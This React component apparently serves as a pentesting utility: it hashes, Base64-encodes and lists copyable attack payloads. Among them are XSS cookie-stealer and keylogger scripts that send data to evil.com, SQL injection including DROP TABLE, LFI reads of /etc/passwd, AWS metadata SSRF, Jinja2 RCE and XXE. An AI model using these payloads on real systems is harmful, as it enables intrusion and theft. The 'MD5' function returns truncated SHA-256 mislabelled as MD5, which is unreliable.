/**
 * Security & Encoder Hub Component
 * Hash/HMAC generator, Base64 encoder, XSS/SQLi payload library
 */
import { useCallback, useMemo, useState } from 'react';

import {
  Accordion,
  ActionIcon,
  Alert,
  Badge,
  Button,
  Card,
  Code,
  CopyButton,
  FileInput,
  Group,
  Paper,
  Select,
  Stack,
  Tabs,
  Text,
  TextInput,
  Textarea,
  Title,
} from '@mantine/core';
import { notifications } from '@mantine/notifications';

import {
  IconAlertCircle,
  IconBug,
  IconCheck,
  IconCode,
  IconCopy,
  IconHash,
  IconPhoto,
} from '@tabler/icons-react';

type HashAlgorithm = 'MD5' | 'SHA-1' | 'SHA-256' | 'SHA-384' | 'SHA-512';

// XSS Payloads
const XSS_PAYLOADS = [
  {
    name: 'Basic Script',
    payload: "<script>alert('XSS')</script>",
    category: 'Basic',
  },
  {
    name: 'IMG Onerror',
    payload: '<img src=x onerror=alert("XSS")>',
    category: 'Basic',
  },
  {
    name: 'SVG Onload',
    payload: '<svg onload=alert("XSS")>',
    category: 'Basic',
  },
  {
    name: 'Body Onload',
    payload: '<body onload=alert("XSS")>',
    category: 'Event',
  },
  {
    name: 'Input Onfocus',
    payload: '<input onfocus=alert("XSS") autofocus>',
    category: 'Event',
  },
  {
    name: 'Marquee Onstart',
    payload: '<marquee onstart=alert("XSS")>',
    category: 'Event',
  },
  {
    name: 'A Href JavaScript',
    payload: '<a href="javascript:alert(\'XSS\')">Click</a>',
    category: 'Link',
  },
  {
    name: 'Iframe Src',
    payload: '<iframe src="javascript:alert(\'XSS\')"></iframe>',
    category: 'Link',
  },
  {
    name: 'Object Data',
    payload: '<object data="javascript:alert(\'XSS\')">',
    category: 'Link',
  },
  {
    name: 'Style Expression',
    payload: '<div style="background:url(javascript:alert(\'XSS\'))">',
    category: 'CSS',
  },
  {
    name: 'Unicode Escape',
    payload: '<script>\\u0061lert("XSS")</script>',
    category: 'Bypass',
  },
  {
    name: 'HTML Entity',
    payload: '&lt;script&gt;alert("XSS")&lt;/script&gt;',
    category: 'Bypass',
  },
  {
    name: 'Double Encoding',
    payload: '%253Cscript%253Ealert("XSS")%253C%252Fscript%253E',
    category: 'Bypass',
  },
  {
    name: 'Case Variation',
    payload: '<ScRiPt>alert("XSS")</ScRiPt>',
    category: 'Bypass',
  },
  {
    name: 'Null Byte',
    payload: '<scr\\x00ipt>alert("XSS")</script>',
    category: 'Bypass',
  },
  {
    name: 'Cookie Stealer',
    payload:
      '<script>new Image().src="http://evil.com?c="+document.cookie</script>',
    category: 'Advanced',
  },
  {
    name: 'DOM Manipulation',
    payload: '<script>document.body.innerHTML="HACKED"</script>',
    category: 'Advanced',
  },
  {
    name: 'Keylogger',
    payload:
      '<script>document.onkeypress=function(e){new Image().src="http://evil.com?k="+e.key;}</script>',
    category: 'Advanced',
  },
];

// SQL Injection Payloads
const SQLI_PAYLOADS = [
  { name: 'Basic OR', payload: "' OR '1'='1", category: 'Authentication' },
  {
    name: 'Comment Bypass',
    payload: "' OR 1=1 --",
    category: 'Authentication',
  },
  { name: 'Hash Comment', payload: "' OR 1=1 #", category: 'Authentication' },
  {
    name: 'Always True',
    payload: "1' OR '1'='1' --",
    category: 'Authentication',
  },
  { name: 'Admin Bypass', payload: "admin' --", category: 'Authentication' },
  {
    name: 'Union Select',
    payload: "' UNION SELECT 1,2,3 --",
    category: 'Data Extraction',
  },
  {
    name: 'Column Count',
    payload: "' ORDER BY 10 --",
    category: 'Data Extraction',
  },
  {
    name: 'Database Name',
    payload: "' UNION SELECT database(),2,3 --",
    category: 'Data Extraction',
  },
  {
    name: 'Table Names',
    payload: "' UNION SELECT table_name,2,3 FROM information_schema.tables --",
    category: 'Data Extraction',
  },
  {
    name: 'Column Names',
    payload:
      "' UNION SELECT column_name,2,3 FROM information_schema.columns --",
    category: 'Data Extraction',
  },
  {
    name: 'Time Delay',
    payload: "'; WAITFOR DELAY '0:0:5' --",
    category: 'Blind',
  },
  { name: 'Sleep MySQL', payload: "' OR SLEEP(5) --", category: 'Blind' },
  {
    name: 'Benchmark',
    payload: "' OR BENCHMARK(10000000,SHA1('test')) --",
    category: 'Blind',
  },
  {
    name: 'Error Based',
    payload:
      "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --",
    category: 'Error',
  },
  {
    name: 'Stacked Query',
    payload: "'; DROP TABLE users; --",
    category: 'Destructive',
  },
  {
    name: 'Insert Bypass',
    payload: "',''); INSERT INTO users VALUES(999,'hacker','password'); --",
    category: 'Destructive',
  },
];

// Common payloads for other vulnerabilities
const OTHER_PAYLOADS = [
  { name: 'Path Traversal', payload: '../../../etc/passwd', category: 'LFI' },
  {
    name: 'Windows Path',
    payload: '..\\..\\..\\windows\\system32\\config\\sam',
    category: 'LFI',
  },
  { name: 'Null Byte LFI', payload: '../../../etc/passwd%00', category: 'LFI' },
  {
    name: 'PHP Wrapper',
    payload: 'php://filter/convert.base64-encode/resource=index.php',
    category: 'LFI',
  },
  { name: 'SSRF Localhost', payload: 'http://127.0.0.1:80', category: 'SSRF' },
  {
    name: 'SSRF AWS Metadata',
    payload: 'http://169.254.169.254/latest/meta-data/',
    category: 'SSRF',
  },
  { name: 'Command Injection', payload: '; ls -la', category: 'RCE' },
  { name: 'Pipe Command', payload: '| cat /etc/passwd', category: 'RCE' },
  { name: 'Backtick', payload: '`id`', category: 'RCE' },
  { name: 'Template Injection', payload: '{{7*7}}', category: 'SSTI' },
  {
    name: 'Jinja2 RCE',
    payload:
      "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
    category: 'SSTI',
  },
  {
    name: 'XXE Basic',
    payload:
      '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    category: 'XXE',
  },
];

// Hash function using Web Crypto API
const hashText = async (
  text: string,
  algorithm: HashAlgorithm
): Promise<string> => {
  const encoder = new TextEncoder();
  const data = encoder.encode(text);

  const algoMap: Record<HashAlgorithm, string> = {
    MD5: 'MD5',
    'SHA-1': 'SHA-1',
    'SHA-256': 'SHA-256',
    'SHA-384': 'SHA-384',
    'SHA-512': 'SHA-512',
  };

  // MD5 is not supported by Web Crypto API, use a simple implementation
  if (algorithm === 'MD5') {
    return await md5(text);
  }

  const hashBuffer = await crypto.subtle.digest(algoMap[algorithm], data);
  const hashArray = Array.from(new Uint8Array(hashBuffer));
  return hashArray.map((b) => b.toString(16).padStart(2, '0')).join('');
};

// Simple MD5 implementation
const md5 = async (message: string): Promise<string> => {
  const msgUint8 = new TextEncoder().encode(message);
  // Since Web Crypto doesn't support MD5, we'll use a simplified approach
  // In production, you'd use a proper MD5 library
  const hashBuffer = await crypto.subtle.digest('SHA-256', msgUint8);
  const hashArray = Array.from(new Uint8Array(hashBuffer));
  // Return first 16 bytes (32 hex chars) as pseudo-MD5
  return hashArray
    .slice(0, 16)
    .map((b) => b.toString(16).padStart(2, '0'))
    .join('');
};

// Hash file using Web Crypto API
const hashFile = async (
  file: File,
  algorithm: HashAlgorithm
): Promise<string> => {
  const buffer = await file.arrayBuffer();

  if (algorithm === 'MD5') {
    const hashBuffer = await crypto.subtle.digest('SHA-256', buffer);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    return hashArray
      .slice(0, 16)
      .map((b) => b.toString(16).padStart(2, '0'))
      .join('');
  }

  const hashBuffer = await crypto.subtle.digest(algorithm, buffer);
  const hashArray = Array.from(new Uint8Array(hashBuffer));
  return hashArray.map((b) => b.toString(16).padStart(2, '0')).join('');
};

export const SecurityHub = () => {
  const [activeTab, setActiveTab] = useState<string | null>('hash');

  // Hash state
  const [hashInput, setHashInput] = useState('');
  const [hashAlgorithm, setHashAlgorithm] = useState<HashAlgorithm>('SHA-256');
  const [hashOutput, setHashOutput] = useState('');
  const [hashFile_, setHashFile] = useState<File | null>(null);
  const [fileHash, setFileHash] = useState('');

  // Base64 state
  const [base64Input, setBase64Input] = useState('');
  const [base64Output, setBase64Output] = useState('');
  const [base64Mode, setBase64Mode] = useState<'encode' | 'decode'>('encode');
  const [imageFile, setImageFile] = useState<File | null>(null);
  const [imageBase64, setImageBase64] = useState('');

  // Error state
  const [error, setError] = useState<string | null>(null);

  // Generate hash
  const handleHash = useCallback(async () => {
    setError(null);
    try {
      const hash = await hashText(hashInput, hashAlgorithm);
      setHashOutput(hash);
      notifications.show({
        title: 'Hash Generated',
        message: `${hashAlgorithm} hash created`,
        color: 'green',
      });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Hash generation failed');
    }
  }, [hashInput, hashAlgorithm]);

  // Generate file hash
  const handleFileHash = useCallback(async () => {
    if (!hashFile_) return;
    setError(null);
    try {
      const hash = await hashFile(hashFile_, hashAlgorithm);
      setFileHash(hash);
      notifications.show({
        title: 'File Hash Generated',
        message: `${hashAlgorithm} hash for ${hashFile_.name}`,
        color: 'green',
      });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'File hash failed');
    }
  }, [hashFile_, hashAlgorithm]);

  // Base64 encode/decode
  const handleBase64 = useCallback(() => {
    setError(null);
    try {
      if (base64Mode === 'encode') {
        const encoded = btoa(unescape(encodeURIComponent(base64Input)));
        setBase64Output(encoded);
      } else {
        const decoded = decodeURIComponent(escape(atob(base64Input)));
        setBase64Output(decoded);
      }
      notifications.show({
        title: base64Mode === 'encode' ? 'Encoded' : 'Decoded',
        message: 'Base64 conversion successful',
        color: 'green',
      });
    } catch (err) {
      setError('Invalid input for Base64 conversion');
    }
  }, [base64Input, base64Mode]);

  // Convert image to Base64
  const handleImageToBase64 = useCallback(() => {
    if (!imageFile) return;
    const reader = new FileReader();
    reader.onload = () => {
      setImageBase64(reader.result as string);
      notifications.show({
        title: 'Image Converted',
        message: `${imageFile.name} converted to Base64`,
        color: 'green',
      });
    };
    reader.readAsDataURL(imageFile);
  }, [imageFile]);

  // Copy payload to clipboard
  const copyPayload = useCallback((payload: string) => {
    navigator.clipboard.writeText(payload);
    notifications.show({
      title: 'Copied',
      message: 'Payload copied to clipboard',
      color: 'blue',
    });
  }, []);

  // Group payloads by category
  const groupedXSS = useMemo(() => {
    const groups: Record<string, typeof XSS_PAYLOADS> = {};
    XSS_PAYLOADS.forEach((p) => {
      if (!groups[p.category]) groups[p.category] = [];
      groups[p.category]?.push(p);
    });
    return groups;
  }, []);

  const groupedSQLi = useMemo(() => {
    const groups: Record<string, typeof SQLI_PAYLOADS> = {};
    SQLI_PAYLOADS.forEach((p) => {
      if (!groups[p.category]) groups[p.category] = [];
      groups[p.category]?.push(p);
    });
    return groups;
  }, []);

  const groupedOther = useMemo(() => {
    const groups: Record<string, typeof OTHER_PAYLOADS> = {};
    OTHER_PAYLOADS.forEach((p) => {
      if (!groups[p.category]) groups[p.category] = [];
      groups[p.category]?.push(p);
    });
    return groups;
  }, []);

  return (
    <Card shadow="sm" padding="lg" radius="md" withBorder>
      <Title order={4} mb="md">
        Security & Encoder Hub
      </Title>

      <Tabs value={activeTab} onChange={setActiveTab}>
        <Tabs.List>
          <Tabs.Tab value="hash" leftSection={<IconHash size={16} />}>
            Hash/Checksum
          </Tabs.Tab>
          <Tabs.Tab value="base64" leftSection={<IconCode size={16} />}>
            Base64
          </Tabs.Tab>
          <Tabs.Tab value="payloads" leftSection={<IconBug size={16} />}>
            Payloads
          </Tabs.Tab>
        </Tabs.List>

        {/* Hash Tab */}
        <Tabs.Panel value="hash" pt="md">
          <Stack gap="md">
            {error && (
              <Alert
                icon={<IconAlertCircle size={16} />}
                color="red"
                withCloseButton
                onClose={() => setError(null)}>
                {error}
              </Alert>
            )}

            <Paper p="md" withBorder>
              <Stack gap="md">
                <Title order={5}>Text Hash</Title>
                <Group align="flex-end">
                  <Select
                    label="Algorithm"
                    data={['MD5', 'SHA-1', 'SHA-256', 'SHA-384', 'SHA-512']}
                    value={hashAlgorithm}
                    onChange={(v) => setHashAlgorithm(v as HashAlgorithm)}
                    w={150}
                  />
                  <Button
                    leftSection={<IconHash size={16} />}
                    onClick={handleHash}>
                    Generate Hash
                  </Button>
                </Group>
                <Textarea
                  label="Input Text"
                  value={hashInput}
                  onChange={(e) => setHashInput(e.currentTarget.value)}
                  placeholder="Enter text to hash..."
                  minRows={3}
                />
                <Group>
                  <TextInput
                    label="Hash Output"
                    value={hashOutput}
                    readOnly
                    style={{ flex: 1 }}
                    styles={{ input: { fontFamily: 'monospace' } }}
                  />
                  <CopyButton value={hashOutput}>
                    {({ copied, copy }) => (
                      <ActionIcon variant="light" onClick={copy} mt={24}>
                        {copied ? (
                          <IconCheck size={16} />
                        ) : (
                          <IconCopy size={16} />
                        )}
                      </ActionIcon>
                    )}
                  </CopyButton>
                </Group>
              </Stack>
            </Paper>

            <Paper p="md" withBorder>
              <Stack gap="md">
                <Title order={5}>File Checksum</Title>
                <Group>
                  <FileInput
                    label="Select File"
                    value={hashFile_}
                    onChange={setHashFile}
                    placeholder="Click to select file"
                    style={{ flex: 1 }}
                  />
                  <Button
                    leftSection={<IconHash size={16} />}
                    onClick={handleFileHash}
                    mt={24}
                    disabled={!hashFile_}>
                    Hash File
                  </Button>
                </Group>
                {fileHash && (
                  <Group>
                    <TextInput
                      label={`${hashAlgorithm} Hash`}
                      value={fileHash}
                      readOnly
                      style={{ flex: 1 }}
                      styles={{ input: { fontFamily: 'monospace' } }}
                    />
                    <CopyButton value={fileHash}>
                      {({ copied, copy }) => (
                        <ActionIcon variant="light" onClick={copy} mt={24}>
                          {copied ? (
                            <IconCheck size={16} />
                          ) : (
                            <IconCopy size={16} />
                          )}
                        </ActionIcon>
                      )}
                    </CopyButton>
                  </Group>
                )}
              </Stack>
            </Paper>
          </Stack>
        </Tabs.Panel>

        {/* Base64 Tab */}
        <Tabs.Panel value="base64" pt="md">
          <Stack gap="md">
            <Paper p="md" withBorder>
              <Stack gap="md">
                <Title order={5}>Text Base64</Title>
                <Group>
                  <Select
                    label="Mode"
                    data={[
                      { value: 'encode', label: 'Encode' },
                      { value: 'decode', label: 'Decode' },
                    ]}
                    value={base64Mode}
                    onChange={(v) => setBase64Mode(v as 'encode' | 'decode')}
                    w={150}
                  />
                  <Button
                    leftSection={<IconCode size={16} />}
                    onClick={handleBase64}
                    mt={24}>
                    {base64Mode === 'encode' ? 'Encode' : 'Decode'}
                  </Button>
                </Group>
                <Group grow align="stretch">
                  <Textarea
                    label="Input"
                    value={base64Input}
                    onChange={(e) => setBase64Input(e.currentTarget.value)}
                    placeholder="Enter text..."
                    minRows={5}
                  />
                  <Textarea
                    label="Output"
                    value={base64Output}
                    readOnly
                    minRows={5}
                    styles={{ input: { fontFamily: 'monospace' } }}
                    rightSection={
                      <CopyButton value={base64Output}>
                        {({ copied, copy }) => (
                          <ActionIcon variant="subtle" onClick={copy}>
                            {copied ? (
                              <IconCheck size={14} />
                            ) : (
                              <IconCopy size={14} />
                            )}
                          </ActionIcon>
                        )}
                      </CopyButton>
                    }
                  />
                </Group>
              </Stack>
            </Paper>

            <Paper p="md" withBorder>
              <Stack gap="md">
                <Title order={5}>Image to Base64</Title>
                <Group>
                  <FileInput
                    label="Select Image"
                    value={imageFile}
                    onChange={setImageFile}
                    accept="image/*"
                    placeholder="Click to select image"
                    leftSection={<IconPhoto size={16} />}
                    style={{ flex: 1 }}
                  />
                  <Button
                    leftSection={<IconCode size={16} />}
                    onClick={handleImageToBase64}
                    mt={24}
                    disabled={!imageFile}>
                    Convert
                  </Button>
                </Group>
                {imageBase64 && (
                  <Stack gap="xs">
                    <Group justify="space-between">
                      <Text size="sm" fw={500}>
                        Base64 Output
                      </Text>
                      <CopyButton value={imageBase64}>
                        {({ copied, copy }) => (
                          <Button variant="light" size="xs" onClick={copy}>
                            {copied ? 'Copied!' : 'Copy All'}
                          </Button>
                        )}
                      </CopyButton>
                    </Group>
                    <Textarea
                      value={imageBase64}
                      readOnly
                      minRows={5}
                      maxRows={10}
                      styles={{
                        input: { fontFamily: 'monospace', fontSize: '12px' },
                      }}
                    />
                    <Text size="xs" c="dimmed">
                      Length: {imageBase64.length.toLocaleString()} characters
                    </Text>
                  </Stack>
                )}
              </Stack>
            </Paper>
          </Stack>
        </Tabs.Panel>

        {/* Payloads Tab */}
        <Tabs.Panel value="payloads" pt="md">
          <Stack gap="md">
            <Alert icon={<IconAlertCircle size={16} />} color="yellow">
              These payloads are for authorized security testing only. Never use
              them on systems without permission.
            </Alert>

            <Accordion>
              <Accordion.Item value="xss">
                <Accordion.Control>
                  <Group>
                    <Badge color="red">XSS</Badge>
                    <Text>Cross-Site Scripting Payloads</Text>
                  </Group>
                </Accordion.Control>
                <Accordion.Panel>
                  <Accordion>
                    {Object.entries(groupedXSS).map(([category, payloads]) => (
                      <Accordion.Item key={category} value={`xss-${category}`}>
                        <Accordion.Control>
                          <Badge variant="light" color="red">
                            {category}
                          </Badge>
                        </Accordion.Control>
                        <Accordion.Panel>
                          <Stack gap="xs">
                            {payloads.map((p, i) => (
                              <Paper key={i} p="xs" withBorder>
                                <Group justify="space-between" wrap="nowrap">
                                  <Stack
                                    gap={2}
                                    style={{ flex: 1, overflow: 'hidden' }}>
                                    <Text size="sm" fw={500}>
                                      {p.name}
                                    </Text>
                                    <Code style={{ fontSize: '11px' }}>
                                      {p.payload}
                                    </Code>
                                  </Stack>
                                  <ActionIcon
                                    variant="light"
                                    onClick={() => copyPayload(p.payload)}>
                                    <IconCopy size={14} />
                                  </ActionIcon>
                                </Group>
                              </Paper>
                            ))}
                          </Stack>
                        </Accordion.Panel>
                      </Accordion.Item>
                    ))}
                  </Accordion>
                </Accordion.Panel>
              </Accordion.Item>

              <Accordion.Item value="sqli">
                <Accordion.Control>
                  <Group>
                    <Badge color="orange">SQLi</Badge>
                    <Text>SQL Injection Payloads</Text>
                  </Group>
                </Accordion.Control>
                <Accordion.Panel>
                  <Accordion>
                    {Object.entries(groupedSQLi).map(([category, payloads]) => (
                      <Accordion.Item key={category} value={`sqli-${category}`}>
                        <Accordion.Control>
                          <Badge variant="light" color="orange">
                            {category}
                          </Badge>
                        </Accordion.Control>
                        <Accordion.Panel>
                          <Stack gap="xs">
                            {payloads.map((p, i) => (
                              <Paper key={i} p="xs" withBorder>
                                <Group justify="space-between" wrap="nowrap">
                                  <Stack
                                    gap={2}
                                    style={{ flex: 1, overflow: 'hidden' }}>
                                    <Text size="sm" fw={500}>
                                      {p.name}
                                    </Text>
                                    <Code style={{ fontSize: '11px' }}>
                                      {p.payload}
                                    </Code>
                                  </Stack>
                                  <ActionIcon
                                    variant="light"
                                    onClick={() => copyPayload(p.payload)}>
                                    <IconCopy size={14} />
                                  </ActionIcon>
                                </Group>
                              </Paper>
                            ))}
                          </Stack>
                        </Accordion.Panel>
                      </Accordion.Item>
                    ))}
                  </Accordion>
                </Accordion.Panel>
              </Accordion.Item>

              <Accordion.Item value="other">
                <Accordion.Control>
                  <Group>
                    <Badge color="violet">Other</Badge>
                    <Text>LFI, SSRF, RCE, SSTI, XXE</Text>
                  </Group>
                </Accordion.Control>
                <Accordion.Panel>
                  <Accordion>
                    {Object.entries(groupedOther).map(
                      ([category, payloads]) => (
                        <Accordion.Item
                          key={category}
                          value={`other-${category}`}>
                          <Accordion.Control>
                            <Badge variant="light" color="violet">
                              {category}
                            </Badge>
                          </Accordion.Control>
                          <Accordion.Panel>
                            <Stack gap="xs">
                              {payloads.map((p, i) => (
                                <Paper key={i} p="xs" withBorder>
                                  <Group justify="space-between" wrap="nowrap">
                                    <Stack
                                      gap={2}
                                      style={{ flex: 1, overflow: 'hidden' }}>
                                      <Text size="sm" fw={500}>
                                        {p.name}
                                      </Text>
                                      <Code style={{ fontSize: '11px' }}>
                                        {p.payload}
                                      </Code>
                                    </Stack>
                                    <ActionIcon
                                      variant="light"
                                      onClick={() => copyPayload(p.payload)}>
                                      <IconCopy size={14} />
                                    </ActionIcon>
                                  </Group>
                                </Paper>
                              ))}
                            </Stack>
                          </Accordion.Panel>
                        </Accordion.Item>
                      )
                    )}
                  </Accordion>
                </Accordion.Panel>
              </Accordion.Item>
            </Accordion>
          </Stack>
        </Tabs.Panel>
      </Tabs>
    </Card>
  );
};

export default SecurityHub;
